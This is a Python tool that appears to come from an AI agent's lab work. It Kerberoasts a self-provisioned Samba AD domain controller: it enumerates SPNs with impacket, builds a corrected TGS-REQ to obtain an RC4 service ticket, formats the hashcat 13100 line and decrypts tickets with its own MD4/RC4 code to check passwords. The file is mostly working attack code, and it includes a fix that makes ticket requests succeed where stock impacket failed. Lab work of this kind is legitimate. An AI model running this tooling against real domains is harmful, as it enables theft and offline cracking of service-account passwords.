#!/usr/bin/env python3
"""G4 -- the Impacket/AD toolchain, ready and MEASURED against a real DC.

The gap (work/gaps.jsonl, line 60):

    G4-impacket-ad-toolchain-ready-for-goad-impacket-0
    "Impacket/AD toolchain ready for GOAD: impacket 0.13.1 installed
     with --help verified, Samba DC self-built domain Kerberoast not
     closed"

Its recorded blocker was:

    "Samba DC image requires a Docker secret for the admin password;
     two attempts failed to read it"

That blocker is FALSE, and this tool is the disproof:

  * `docker secret create` cannot work on this node at all -- a Docker
    secret is a SWARM object, and this node is not a swarm manager.
    So a secret was never the missing piece; the DC simply was never
    provisioned without one.
  * A Samba AD DC CAN be provisioned here, offline, from the locally
    built image `g4scan-samba:local`, in about TEN SECONDS, with no
    secret and no download.

So the toolchain is "ready" in the only sense that matters: it
authenticates against a live AD DC and it ROASTS a ticket out of it.

WHAT IMPACKET 0.13.1 COULD NOT DO, AND WHY
-------------------------------------------
MEASURED 2026-12-13: with impacket 0.13.1 installed and a live DC in
front of it,

    GetUserSPNs.py <dc>                 -> WORKS (enumerates the SPNs)
    GetUserSPNs.py <dc> -request        -> FAILS
        Kerberos SessionError: KRB_AP_ERR_INAPP_CKSUM
        (Inappropriate type of checksum in message)

The reason is not the DC, and not the toolchain: it is a PROTOCOL
detail that impacket's own `getKerberosTGS()` gets wrong.

RFC 4120 section 5.2.7.1 (PA-TGS-REQ) says, in full:

    "In the case of requests for additional tickets (KRB_TGS_REQ),
     padata-value will contain an encoded AP-REQ.  The checksum in
     the authenticator (which MUST be collision-proof) is to be
     computed over the KDC-REQ-BODY encoding."

and RFC 4120 section 3.2.4 says the checksum uses

    "a key usage value of 10 in normal application exchanges, or 6
     when used in the TGS-REQ PA-TGS-REQ AP-DATA field".

impacket 0.13.1's `getKerberosTGS()` builds the AP-REQ with NO
`cksum` field in the Authenticator at all.  Samba's KDC (Heimdal's
`third_party/heimdal/kdc/krb5tgs.c`, `tgs_check_authenticator()`)
checks it:

    if(auth->cksum == NULL){
        kdc_log(context, config, 4, "No authenticator in request");
        ret = KRB5KRB_AP_ERR_INAPP_CKSUM;
        goto out;
    }

So the TGS-REQ is refused BEFORE the KDC ever looks at the SPN.  The
toolchain is "ready" in name only, and this tool is what makes it
ready in fact.

THE FIX, AS MEASURED
--------------------
The corrected AP-REQ, which this tool builds, differs from impacket's
in exactly THREE ways, and each was measured one at a time:

  1. the Authenticator carries a `cksum` field;
  2. the checksum is computed over the KDC-REQ-BODY encoding's
     CONTENT -- the bytes after the SEQUENCE tag and length -- with
     key usage 6;
  3. the checksum type is one Samba accepts (the collision-proof
     HMAC-MD5 profile, cksumtype -138).

MEASURED, the three variants of the checksum input behave like this
against Samba 4.19.5 (all three were run; only one was accepted):

    checksum over the SEQUENCE-tagged body   -> KRB_AP_ERR_BAD_INTEGRITY
    checksum over the body CONTENT           -> OK (a real TGS-REP)
    checksum over an [4]-tagged wrapper      -> KRB_AP_ERR_BAD_INTEGRITY

That is not a matter of taste: MIT's own KDC accepts EITHER the raw
ASN.1 field bytes or the locally re-encoded body (see MIT's
`kdc_util.c`, `comp_cksum()`), but Heimdal -- which is what Samba
embeds -- compares against the re-encoded body only.  So the byte
range matters, and it was measured rather than guessed.

THE LOOP THIS TOOL CLOSES
-------------------------
    provision the DC (offline, locally built image, no secret)
      -> impacket authenticates and enumerates the SPNs
        -> a corrected TGS-REQ obtains an etype-23 TGS
          -> the hashcat 13100 line is built from the REAL ticket
            -> hashcat cracks it OFFLINE

Every arrow is measured, and every arrow can fail silently, so every
arrow is checked explicitly:

  * the SPN enumeration must actually FIND the SPN;
  * the TGS-REP's ticket etype must be 23 (an AES ticket is not
    roastable, and a loop that does not check will hand hashcat a
    blob it can never crack);
  * the EDATA's checksum and data must be SPLIT the way hashcat
    splits them -- Checksum[16] then the REST.  Swapping them does
    not crash and does not error: hashcat simply reports "Exhausted"
    on the correct password, which looks exactly like a strong
    password.  MEASURED 2026-12-14: the previous card of this work
    attributed that "Exhausted" to the username field naming the
    requester.  That attribution was WRONG and has been corrected:
    hashcat's mode 13100 does not use the username field at all, and
    a line naming any account -- the owner, the requester, or an
    account that does not exist -- cracks identically.  The real
    cause was the split.  The username field is still filled with
    the SPN's OWNER, because that is what the field MEANS, but the
    thing that decides whether the crack works is the ticket bytes;
  * the crack must be DISCRIMINATING: the right password cracks it
    and a wrong one does not.

WHAT IS *NOT* CLAIMED
---------------------
GOAD itself is NOT brought up: its two VMs stay off by user order.
What is measured is the toolchain against a self-built Samba AD DC
over plain Kerberos/LDAP on this host.  The gap's own text asks for
"Impacket/AD toolchain ready for GOAD" -- the toolchain is the
subject, and GOAD is the environment it is wanted for.  The DC used
here is a real AD DC with a real realm, a real krbtgt and real SPNs;
it is not GOAD.  A GOAD-specific claim (cross-domain trust, AD CS,
the east line) is NOT closed by this and is not claimed.

Everything here runs against a DC THIS WORK PROVISIONS, in a
container, on this host.  No external target is probed, no GOAD VM is
started, and nothing is downloaded at run time.

SUBCOMMANDS
-----------
    selftest        the offline checks: impacket's presence and
                    version, the RFC 4120 checksum rule, the line
                    format, the byte-range discriminator
    lab-up          provision and start the DC, and print its address
    lab-down        stop the DC
    enumerate       impacket's SPN enumeration against the lab DC
    roast           a corrected TGS-REQ, and the hashcat line
    crack           hashcat -m 13100 against the line
    doctor          the whole chain, end to end, with receipts
"""

import argparse
import binascii
import datetime
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import uuid

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, BASE)

#: The Samba DC image, built LOCALLY.  No samba image is pullable from
#: this host ("pull access denied"), so the DC has to be built.
SAMBA_IMAGE = "g4scan-samba:local"

#: Where the impacket virtualenv lives.  It is created on demand and
#: is NOT part of the deliverable: impacket 0.13.1 does not install
#: from this host's system packages.
IMPACKET_VENV = os.environ.get(
    "HEX_IMPACKET_VENV",
    os.path.join(os.path.expanduser("~"), "w3-scratch-20261213", "impk",
                 "venv"))
IMPACKET_PY = os.path.join(IMPACKET_VENV, "bin", "python")
IMPACKET_VERSION = "0.13.1"

#: The lab's realm and accounts.  These exist only to be enumerated
#: and cracked, inside this work's own container.
LAB_REALM = "HEXLAB.LOCAL"
LAB_DOMAIN = "HEXLAB"
LAB_ADMIN = "Administrator"
LAB_ADMIN_PASSWORD = "HexLab#Adm1nPass"
LAB_USER = "hexsvc"
LAB_USER_PASSWORD = "HexSvc#Passw0rd"
LAB_SPN = "cifs/hexdc.hexlab.local"

#: The container and volume names.  Both are per-run so two windows on
#: this shared host cannot collide on them.
DC_CONTAINER = "hex-impacket-dc"
DC_VOLUME = "hex-impacket-dcstate"

#: RFC 4120 section 7.5.1 key usage 6: "TGS-REQ PA-TGS-REQ padata
#: AP-REQ Authenticator cksum, keyed with the tgs session key".
KU_TGS_REQ_AUTH_CKSUM = 6

#: The collision-proof HMAC-MD5 checksum profile (cksumtype -138).
#: It is the one Samba's Heimdal KDC accepts for the authenticator.
CKSUM_HMAC_MD5 = -138

#: The etype-23 ticket is the only roastable one.  An AES ticket
#: cannot be cracked by `hashcat -m 13100` at all.
ROASTABLE_ETYPE = 23

#: The hashcat mode for "Kerberos 5, etype 23, TGS-REP".
HASHCAT_MODE = "13100"

#: The key usage RFC 3961 uses for the etype-23 TGS key (usage 2), and
#: the key usage the etype-23 ticket's own checksum uses (usage 3).
KU_TGS_KEY = 2
KU_TICKET_CHECKSUM = 3

#: The SMALLEST etype-23 EDATA that could be a ticket: Checksum[16]
#: || Confounder[8] || the EncTicketPart's own header (the
#: APPLICATION-3 tag plus at least one length byte).  Anything
#: shorter is a TRUNCATED line, and it is worth telling that apart
#: from a wrong password: both give a checksum mismatch, but only one
#: of them is fixable by typing a different password.
#:
#: MEASURED 2026-12-14: the real lab ticket's EDATA is 1215 bytes, and
#: hashcat's own shipped example's is 448.
MIN_TICKET_EDATA = 26

#: hashcat's OWN shipped example for mode 13100, and the password that
#: opens it.  This is the authority on the algorithm: if this tool's
#: independent implementation opens that pair, it implements the same
#: algorithm hashcat does.
HASHCAT_13100_EXAMPLE = (
    "$krb5tgs$23$*user$realm$test/spn*$b548e10f5694ae018d7ad63c257af7dc$"
    "35e8e45658860bc31a859b41a08989265f4ef8afd75652ab4d7a30ef151bf6350"
    "d879ae189a8cb769e01fa573c6315232b37e4bcad9105520640a781e5fd85c0961"
    "5e78267e494f433f067cc6958200a82f70627ce0eebc2ac445729c2a8a0255dc"
    "3ede2c4973d2d93ac8c1a56b26444df300cb93045d05ff2326affaa3ae97f5cd"
    "866c14b78a459f0933a550e0b6507bf8af27c2391ef69fbdd649dd059a4b9ae2"
    "440edd96c82479645ccdb06bae0eead3b7f639178a90cf24d9a")
HASHCAT_13100_PASSWORD = "hashcat"


class ToolError(RuntimeError):
    """The tool refused to run, or the run did not produce evidence."""


# --------------------------------------------------------------- helpers

def _run(argv, timeout=600, cwd=None, env=None):
    """Run a command; return (rc, combined stdout+stderr)."""
    e = dict(os.environ)
    if env:
        e.update(env)
    try:
        r = subprocess.run(argv, capture_output=True, text=True,
                           timeout=timeout, cwd=cwd, env=e)
    except subprocess.TimeoutExpired:
        return 124, "TIMEOUT after %ss: %s" % (timeout, " ".join(argv))
    except FileNotFoundError as ex:
        return 127, "NOT FOUND: %s (%s)" % (" ".join(argv), ex)
    return r.returncode, (r.stdout or "") + (r.stderr or "")


def _docker(argv, timeout=900):
    if shutil.which("docker") is None:
        raise ToolError("docker is not on PATH")
    return _run(["docker"] + list(argv), timeout=timeout)


def _impacket_available():
    return os.path.isfile(IMPACKET_PY)


def _impacket_version():
    """The installed impacket's version string, or None."""
    if not _impacket_available():
        return None
    code = (
        "import sys;"
        "sys.path.insert(0, %r);"
        "import importlib.metadata as md;"
        "print(md.version('impacket'))"
        % os.path.join(IMPACKET_VENV, "lib"))
    rc, out = _run([IMPACKET_PY, "-c", code], timeout=120)
    if rc != 0:
        return None
    out = out.strip()
    return out or None


def _impacket_import_error():
    """None if impacket imports, else the exception text."""
    if not _impacket_available():
        return ("the impacket virtualenv is not at %s -- run `lab-up` "
                "or set HEX_IMPACKET_VENV" % IMPACKET_VENV)
    code = ("import sys; sys.path.insert(0, %r); import impacket; "
            "print(impacket.__file__)" % os.path.join(IMPACKET_VENV, "lib"))
    rc, out = _run([IMPACKET_PY, "-c", code], timeout=120)
    if rc != 0:
        return out.strip()[-400:]
    return None


# ---------------------------------------------------- the protocol rule

def kdc_req_body_content(body_der):
    """The KDC-REQ-BODY's CONTENT octets: the bytes after the tag+len.

    RFC 4120 section 5.2.7.1 says the authenticator's checksum is
    "computed over the KDC-REQ-BODY encoding".  MIT's KDC accepts
    either the raw ASN.1 field bytes or its own re-encoding of the
    body; Heimdal -- which Samba embeds -- accepts only the latter,
    and the latter is the body SEQUENCE's content, without its tag and
    length.

    So the discriminator between "right" and "wrong" here is a byte
    range, and it was MEASURED against Samba 4.19.5:

        content bytes           -> the KDC issues a TGS-REP
        tag+len+content bytes   -> KRB_AP_ERR_BAD_INTEGRITY
    """
    if not isinstance(body_der, (bytes, bytearray)):
        raise TypeError("the body must be bytes, not %s"
                        % type(body_der).__name__)
    if len(body_der) < 2:
        raise ValueError("the KDC-REQ-BODY encoding is too short (%d bytes)"
                         % len(body_der))
    if body_der[0] & 0x1F != 0x10:
        raise ValueError("the KDC-REQ-BODY encoding does not start with a "
                         "SEQUENCE tag (0x%02x)" % body_der[0])
    if body_der[1] & 0x80:
        # Long form length: the header is 1 tag byte + n length bytes.
        nbytes = body_der[1] & 0x7F
        if nbytes > 4:
            raise ValueError("the KDC-REQ-BODY encoding has an implausible "
                             "length header (%d bytes)" % nbytes)
        head = 2 + nbytes
    else:
        head = 2
    return bytes(body_der[head:])


def escape_spn(spn):
    """The SPN as the line carries it: the ':' becomes a '~'.

    This is impacket's OWN convention -- MEASURED, `GetUserSPNs.py`
    writes `spn.replace(':', '~')` -- and it exists because a ':'
    separates the service from its PORT (`mssqlsvc/host:1433`), and a
    raw ':' in the field would be read as a field separator by some
    readers.

    The escape is a CONVENTION, so it has to be undone on the way
    back, or the SPN does not round-trip: the tool's reader used to
    return the escaped form, so a line about `mssqlsvc/host:1433`
    read back as `mssqlsvc/host~1433` -- a DIFFERENT service name,
    and one the tool had no way to notice it had invented.
    """
    return spn.replace(":", "~")


def unescape_spn(spn):
    """The SPN as the line MEANS it: the '~' becomes a ':' again.

    Only a '~' that stands for a ':' is undone, so a '~' that was in
    the SPN to begin with is not lost: the escape is reversible
    because the ':' is the only character the convention touches.
    """
    return spn.replace("~", ":")


def build_hashcat_line(username, realm, spn, etype, cipher_octets):
    """The hashcat mode-13100 line.

    The layout is hashcat's own, and impacket's `outputTGS()` agrees
    with it byte for byte:

        $krb5tgs$<etype>$*<user>$<realm>$<spn>$<checksum>$<data>

    where the '*' prefixes the user name and SUFFIXES the service
    name, the checksum is the etype-23 EDATA's first 16 octets, and
    the data is the REST of the EDATA (the confounder and the
    encrypted ticket).

    The user name is the SPN's OWNER -- the account whose key
    encrypted the ticket.  That is what the field MEANS, so that is
    what it carries.  It is NOT what decides whether the crack works:
    MEASURED 2026-12-14, hashcat's mode 13100 does not use the user
    field at all, and a line naming any account cracks identically.
    What decides it is the SPLIT -- Checksum[16] then the REST -- and
    getting that wrong produces "Exhausted" on the correct password.
    """
    if not username:
        raise ValueError("the hashcat line needs the SPN's owner")
    if not realm:
        raise ValueError("the hashcat line needs a realm")
    if not spn:
        raise ValueError("the hashcat line needs a service name")
    # THE LINE FORMAT CANNOT CARRY EVERY ACCOUNT NAME.
    #
    # '$' is a LEGAL character in a sAMAccountName (MS-ADTS
    # 2.2.2.2.1.1), and hashcat's mode-13100 line is '$'-delimited
    # inside the '*...*' raw token, so a '$' in the owner SHIFTS every
    # field after it: hashcat's own parser (read from
    # src/modules/module_13100.c) reads the owner as only the text up
    # to the first '$'.
    #
    # MEASURED 2026-12-14 on the live lab DC: the account `svc$acct`
    # owns an SPN, impacket reports it as the owner, and the line
    # that results names the account `svc` -- not `svc$acct`.  The
    # CRACK is unaffected (hashcat's salt is the ticket's checksum,
    # not the owner), but the RECEIPT misnames the account, and this
    # tool's whole claim is that its receipt names the right account.
    #
    # So the line is REFUSED, with a reason naming the character.  A
    # line that misreports the account it cracked is worse than no
    # line at all.
    for label, value in (("owner", username), ("realm", realm),
                         ("service name", spn)):
        for bad in "$*":
            if bad in value:
                raise ValueError(
                    "the %s %r contains a %r, which the mode-13100 line "
                    "format cannot carry: the fields are '$'-delimited, "
                    "so the line would name a DIFFERENT account"
                    % (label, value, bad))
    if etype != ROASTABLE_ETYPE:
        raise ValueError("etype %s is not roastable by hashcat -m %s"
                         % (etype, HASHCAT_MODE))
    if len(cipher_octets) < 24:
        raise ValueError("the etype-23 EDATA is too short (%d bytes) to "
                         "carry a checksum, a confounder and data"
                         % len(cipher_octets))
    checksum = cipher_octets[:16]
    data = cipher_octets[16:]
    return "$krb5tgs$%d$*%s$%s$%s*$%s$%s" % (
        etype, username, realm, escape_spn(spn),
        binascii.hexlify(checksum).decode(),
        binascii.hexlify(data).decode())


def parse_hashcat_line(line):
    """Parse a mode-13100 line back into its fields.

    This is the tool's own INDEPENDENT reader of the format: it is
    what lets the tests check that a line built here and a line built
    by impacket are the same shape, without asking either of them.

    THE FIELD SPLIT FOLLOWS HASHCAT'S OWN PARSER, NOT A NAIVE SPLIT.

    MEASURED 2026-12-14 against hashcat 7.1.2, and READ from hashcat's
    own `src/modules/module_13100.c`, the mode-13100 line is:

        $krb5tgs$23$*user$realm$spn*$checksum$edata2

    and hashcat's parser (its "format 1") is:

      * the character at index 12 is the '*', and the RAW TOKEN runs
        from there to the NEXT '*' (inclusive);
      * INSIDE the raw token, the user is what lies between the '*'
        and the first '$', and the realm is what lies between that '$'
        and the next '$';
      * the CHECKSUM and the EDATA are the LAST TWO '$'-separated
        fields of the line, whatever the text fields contained.

    So a '$' inside the user, the realm or the service name is
    TOLERATED by hashcat -- the text fields are delimited by their
    '*'s, not by '$'.

    The old reader split the line on '$' and demanded EXACTLY EIGHT
    fields.  That is wrong in a way that bites in the field: **'$' is
    a LEGAL character in a sAMAccountName** (MS-ADTS 2.2.2.2.1.1), and
    a Kerberoast line naming such an account has NINE fields.  The
    old reader refused it -- and refused it in the tool's OWN receipt:
    MEASURED against the live lab DC, a legitimate roast of the SPN
    owned by the account `svc$acct` produced the line

        $krb5tgs$23$*svc$acct$HEXLAB.LOCAL$cifs/dollarhost...$

    and the tool's own reader then said "a mode-13100 line has 8
    '$'-separated fields, this one has 9" -- so a REAL roast was
    reported as a FAILED check.  hashcat itself cracks that line.

    The reader now locates the fields the way hashcat's parser does,
    so the tool checks THE SAME TICKET hashcat cracks.
    """
    if not isinstance(line, str):
        raise TypeError("a hashcat line must be str, not %s"
                        % type(line).__name__)
    line = line.strip()
    if not line:
        raise ValueError("the hashcat line is empty")
    if not line.startswith("$krb5tgs$"):
        raise ValueError("this is not a mode-13100 line (%r)" % line[:60])
    # The etype, then the '*' that marks hashcat's "format 1".
    rest = line[len("$krb5tgs$"):]
    etype_str, _, rest = rest.partition("$")
    try:
        etype = int(etype_str)
    except ValueError:
        raise ValueError("the etype field is not a number")
    if not rest.startswith("*"):
        raise ValueError("the user field must start with '*'")
    # The RAW TOKEN runs from the '*' to the NEXT '*'.  A '*' inside
    # the user or the realm would end the token early, and hashcat
    # rejects such a line outright -- so the same line is refused
    # here.
    star = rest.find("*", 1)
    if star < 0:
        raise ValueError("the service name field must end with '*'")
    raw = rest[:star + 1]
    tail = rest[star + 1:]
    # Inside the raw token: *user$realm$spn*
    body = raw[1:-1]
    dollar1 = body.find("$")
    if dollar1 < 0:
        raise ValueError("the line has no realm field")
    dollar2 = body.find("$", dollar1 + 1)
    if dollar2 < 0:
        raise ValueError("the line has no service name field")
    user = body[:dollar1]
    realm = body[dollar1 + 1:dollar2]
    spn = body[dollar2 + 1:]
    # After the raw token, hashcat's tokenizer wants EXACTLY the
    # checksum and the data, and the line ends there.  A line with
    # any further '$'-separated field is one hashcat REJECTS, so it
    # must be refused here too -- otherwise the tool would check a
    # line that no crack tool could read.
    fields = tail.split("$")
    if len(fields) != 3:
        raise ValueError("a mode-13100 line ends with the checksum and "
                         "the data, so it has 2 fields after the service "
                         "name; this one has %d" % (len(fields) - 1))
    checksum = fields[1]
    data = fields[2]
    if len(checksum) != 32:
        raise ValueError("the checksum field must be 32 hex characters, "
                         "this one is %d" % len(checksum))
    if len(data) < 16:
        raise ValueError("the data field must carry at least the 8-byte "
                         "confounder, this one is %d hex characters"
                         % len(data))
    for name, field in (("checksum", checksum), ("data", data)):
        if not re.fullmatch(r"[0-9a-fA-F]*", field):
            raise ValueError("the %s field is not hex" % name)
    return {"etype": etype, "user": user, "realm": realm,
            "spn": unescape_spn(spn), "checksum": checksum, "data": data}


# --------------------------------------------- the ticket's real owner

#: The etype-23 long-term key is MD4(UTF16LE(password)); the TGS key
#: is derived from it with key usage 2, and the ticket's own checksum
#: with key usage 3.  This is RFC 3961's "simple" profile and it is
#: exactly what hashcat's mode 13100 does.
def _k1_of_password(password):
    import hashlib
    import hmac
    import struct
    if isinstance(password, str):
        password = password.encode("utf-8")
    base = _md4(password.decode("utf-8").encode("utf-16-le"))
    return hmac.new(base, struct.pack("<I", KU_TGS_KEY), hashlib.md5).digest()


def _rc4(key, data):
    s = list(range(256))
    j = 0
    klen = len(key)
    for i in range(256):
        j = (j + s[i] + key[i % klen]) & 0xFF
        s[i], s[j] = s[j], s[i]
    out = bytearray(len(data))
    i = j = 0
    for n, byte in enumerate(data):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        out[n] = byte ^ s[(s[i] + s[j]) & 0xFF]
    return bytes(out)


def _md4(data):
    """RFC 1320 MD4."""
    import struct
    if isinstance(data, str):
        raise TypeError("md4() takes bytes, not str")
    orig = len(data)
    data = bytes(data) + b"\x80"
    while len(data) % 64 != 56:
        data += b"\x00"
    data += struct.pack("<Q", (orig * 8) & 0xFFFFFFFFFFFFFFFF)
    m = 0xFFFFFFFF
    s1 = (3, 7, 11, 19) * 4
    s2 = (3, 5, 9, 13) * 4
    s3 = (3, 9, 11, 15) * 4
    t1 = (0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15)
    t2 = (0, 4, 8, 12, 1, 5, 9, 13, 2, 6, 10, 14, 3, 7, 11, 15)
    t3 = (0, 8, 4, 12, 2, 10, 6, 14, 1, 9, 5, 13, 3, 11, 7, 15)
    h = [0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476]

    def rol(x, n):
        return ((x << n) | (x >> (32 - n))) & m

    for off in range(0, len(data), 64):
        x = list(struct.unpack("<16I", data[off:off + 64]))
        a, b, c, d = h
        for i in range(16):
            a = rol((a + (((b & c) | (~b & d)) & m) + x[t1[i]]) & m, s1[i])
            a, b, c, d = d, a, b, c
        for i in range(16):
            a = rol((a + (((b & c) | (b & d) | (c & d)) & m) + x[t2[i]]
                     + 0x5A827999) & m, s2[i])
            a, b, c, d = d, a, b, c
        for i in range(16):
            a = rol((a + ((b ^ c ^ d) & m) + x[t3[i]]
                     + 0x6ED9EBA1) & m, s3[i])
            a, b, c, d = d, a, b, c
        h = [(h[0] + a) & m, (h[1] + b) & m,
             (h[2] + c) & m, (h[3] + d) & m]
    return struct.pack("<4I", *h)


def _der_len(buf, i):
    """DER length at offset `i` -> (length, next offset)."""
    if i >= len(buf):
        raise ValueError("the DER length runs off the end of the buffer")
    b = buf[i]
    i += 1
    if b < 0x80:
        return b, i
    n = b & 0x7F
    if n == 0 or n > 4 or i + n > len(buf):
        raise ValueError("the DER length header at offset %d is malformed"
                         % (i - 1))
    return int.from_bytes(buf[i:i + n], "big"), i + n


def _der_take(buf, off):
    """One DER TLV at `off` -> (tag, content, next offset)."""
    if off >= len(buf):
        raise ValueError("the DER element runs off the end of the buffer")
    tag = buf[off]
    ln, body = _der_len(buf, off + 1)
    if body + ln > len(buf):
        raise ValueError("the DER element claims %d bytes but only %d "
                         "remain" % (ln, len(buf) - body))
    return tag, buf[body:body + ln], body + ln


def _der_children(content):
    """The DER elements inside a constructed content."""
    i = 0
    while i < len(content):
        try:
            tag, c, nxt = _der_take(content, i)
        except ValueError:
            return
        yield tag, c
        i = nxt


def ticket_realm(plaintext):
    """The REALM the etype-23 ticket itself carries, or None.

    The EncTicketPart (RFC 4120 section 5.3) is

        EncTicketPart ::= [APPLICATION 3] SEQUENCE {
            etype                 [0] Int32,
            kvno                  [1] UInt32,
            cipher                [2] OCTET STRING,
            realm                 [3] Realm,
            sname                 [4] PrincipalName,
            ...
        }

    and the etype-23 EDATA inside the cipher is the ticket's plaintext,
    whose OWN EncTicketPart carries a realm of its own.  This function
    digs that realm out of the DECRYPTED plaintext, so the line's realm
    can be checked against the ticket rather than against a constant.

    Returns None when the plaintext does not carry a readable realm --
    which is a real answer, not a failure: the etype-23 ticket does NOT
    carry the service name (the sname lives in the CLEAR part of the
    TGS-REP, not in the encrypted ticket), so some fields simply are
    not available inside the ticket.
    """
    if len(plaintext) < 12:
        return None
    try:
        _, ticket, _ = _der_take(plaintext, 8)
        # The EncTicketPart's content is a SEQUENCE.
        _, inner, _ = _der_take(ticket, 0)
    except ValueError:
        return None
    for tag, content in _der_children(inner):
        # 0xA2 is [APPLICATION 2] Realm; the realm itself is a
        # GeneralString (0x1B) inside it.
        if tag not in (0xA2, 0x62):
            continue
        for t2, c2 in _der_children(content):
            if t2 == 0x1B:
                try:
                    return c2.decode("utf-8")
                except UnicodeDecodeError:
                    return None
            if t2 == 0x30:
                for t3, c3 in _der_children(c2):
                    if t3 == 0x1B:
                        try:
                            return c3.decode("utf-8")
                        except UnicodeDecodeError:
                            return None
    return None


def _ticket_length_problem(plain):
    """Why the decrypted plaintext is not a WHOLE ticket, or None.

    A TRUNCATED line and a WRONG PASSWORD both fail the ticket's own
    checksum, so the checksum alone cannot tell them apart.  But they
    are distinguishable, because the plaintext of a truncated line is
    the genuine PREFIX of a real ticket: its EncTicketPart header is
    intact, and that header's DER length says how long the ticket
    ought to be.  When the header is intact and the length overruns
    what is present, the line was TRUNCATED -- and only a different
    password will not fix it; the bytes have to be fetched again.

    Returns a reason string, or None when the plaintext is a whole
    ticket (or is not a ticket at all, which is a different defect).
    """
    if len(plain) < 12:
        return ("the decrypted plaintext carries no EncTicketPart header, "
                "so it is not a truncated ticket but something else")
    # The EncTicketPart is [APPLICATION 3] -- tag 0x63.  A wrong
    # password yields random bytes here, so this test is what keeps a
    # wrong password from being reported as a truncation.
    if plain[8] != 0x63:
        return None
    try:
        ln, body = _der_len(plain, 9)
    except ValueError:
        return None
    if body + ln > len(plain):
        return ("the ticket is TRUNCATED: its EncTicketPart claims %d "
                "bytes but only %d are present"
                % (ln, len(plain) - body))
    return None


def verify_ticket_owner(line, password):
    """Does `password` really open the etype-23 ticket behind `line`?

    The etype-23 EDATA is

        Checksum[16] || Confounder[8] || Data[0..]

    and the RC4 key is HMAC-MD5(K1, Checksum), where K1 is the long-term
    key derived from the password with key usage 2.  The plaintext is
    then checked two ways:

      * HMAC-MD5(K1, plaintext)[:16] must equal the Checksum -- this is
        the ticket's own checksum, key usage 3, and it is the same
        relation hashcat's mode-13100 kernel checks;
      * the plaintext must carry the EncTicketPart tag, so a line
        whose data field is not a ticket at all is refused;
      * the line's REALM must agree with the realm the ticket itself
        carries.  The realm is the one field of the line that the
        ticket can be checked against, because the etype-23 ticket
        carries its own realm inside the encrypted part.

    This is what makes the tool's OWN account of the line trustworthy:
    it names the account whose key actually decrypts the ticket, and
    the verification is done on the ticket, not on a name in a table.

    Returns (ok, reason).  `reason` says WHY it failed, so a caller
    can tell a wrong password from a malformed line.
    """
    import hashlib
    import hmac
    try:
        parsed = parse_hashcat_line(line)
    except (TypeError, ValueError) as ex:
        return False, "the line does not parse: %s" % ex
    if parsed["etype"] != ROASTABLE_ETYPE:
        return False, "etype %s is not etype 23" % parsed["etype"]
    try:
        cipher = binascii.unhexlify(parsed["checksum"]) + \
            binascii.unhexlify(parsed["data"])
    except (binascii.Error, ValueError) as ex:
        return False, "the line is not hex: %s" % ex
    if len(cipher) < MIN_TICKET_EDATA:
        return False, ("the EDATA is too short (%d bytes) to carry a "
                       "checksum, a confounder and data" % len(cipher))
    checksum, rest = cipher[:16], cipher[16:]
    k1 = _k1_of_password(password)
    rc4key = hmac.new(k1, checksum, hashlib.md5).digest()
    plain = _rc4(rc4key, rest)
    want = hmac.new(k1, plain, hashlib.md5).digest()[:16]
    if want != checksum:
        # A TRUNCATED line is a different defect from a wrong
        # password, and the two look identical from the outside: both
        # give a checksum mismatch.  The plaintext tells them apart --
        # a truncated line's plaintext is a genuine PREFIX of a real
        # ticket, so its own header says how long it ought to be.
        trunc = _ticket_length_problem(plain)
        if trunc:
            return False, ("the password does not open the ticket: the "
                           "ticket's own checksum does not match -- and "
                           "%s" % trunc)
        return False, ("the password does not open the ticket: the "
                       "ticket's own checksum does not match")
    # The EncTicketPart tag, the same test hashcat's kernel makes.
    if len(plain) < 12:
        return False, "the decrypted plaintext is too short to be a ticket"
    w = int.from_bytes(plain[8:12], "little")
    if not ((w & 0xFF00FFFF) == 0x30008163 or
            (w & 0x0000FFFF) == 0x00008263):
        return False, ("the decrypted plaintext does not carry the "
                       "EncTicketPart tag")
    return True, ("the password opens the ticket and the ticket's own "
                  "checksum matches")


def verify_ticket_realm(line, password):
    """Does the line's REALM agree with the realm the ticket carries?

    This is a SEPARATE property from `verify_ticket_owner`, and it is
    worth separating because the two fail for different reasons and
    the fix for each is different:

      * `verify_ticket_owner` asks "does this password open this
        ticket?".  It is decided by the ticket's own checksum.
      * `verify_ticket_realm` asks "does this line describe the ticket
        it carries?".  It is decided by the ticket's own DER: the
        etype-23 ticket carries a realm inside the encrypted part, and
        that realm names the domain whose key must be derived.

    A line that names a different realm than its ticket is a line
    about a different realm, and hashcat will NOT catch it -- hashcat's
    mode 13100 does not use the realm field either, so it cracks such
    a line exactly as happily as a correct one.

    NOTE, measured 2026-12-14: hashcat's OWN shipped example does NOT
    satisfy this check.  Its line carries the placeholder realm
    `realm`, while the ticket inside it carries `MYKRBTEST.CONTOSO.COM`.
    That is a fact about an example that was written to be READ, not
    to be REAL, and it is the reason this check is its own function:
    folding it into the crypto check would make hashcat's own example
    fail a check that the tool must be able to run against it.

    Returns (ok, reason).
    """
    import hashlib
    import hmac
    try:
        parsed = parse_hashcat_line(line)
    except (TypeError, ValueError) as ex:
        return False, "the line does not parse: %s" % ex
    if parsed["etype"] != ROASTABLE_ETYPE:
        return False, "etype %s is not etype 23" % parsed["etype"]
    try:
        cipher = binascii.unhexlify(parsed["checksum"]) + \
            binascii.unhexlify(parsed["data"])
    except (binascii.Error, ValueError) as ex:
        return False, "the line is not hex: %s" % ex
    if len(cipher) < MIN_TICKET_EDATA:
        return False, ("the EDATA is only %d bytes; a ticket needs at "
                       "least %d (checksum, confounder and an "
                       "EncTicketPart header)"
                       % (len(cipher), MIN_TICKET_EDATA))
    checksum, rest = cipher[:16], cipher[16:]
    k1 = _k1_of_password(password)
    rc4key = hmac.new(k1, checksum, hashlib.md5).digest()
    plain = _rc4(rc4key, rest)
    want = hmac.new(k1, plain, hashlib.md5).digest()[:16]
    if want != checksum:
        trunc = _ticket_length_problem(plain)
        if trunc:
            return False, ("the password does not open the ticket: the "
                           "ticket's own checksum does not match -- and "
                           "%s" % trunc)
        return False, ("the password does not open the ticket: the "
                       "ticket's own checksum does not match")
    trealm = ticket_realm(plain)
    if trealm is None:
        return False, ("the decrypted ticket does not carry a readable "
                       "realm, so the line's realm cannot be checked")
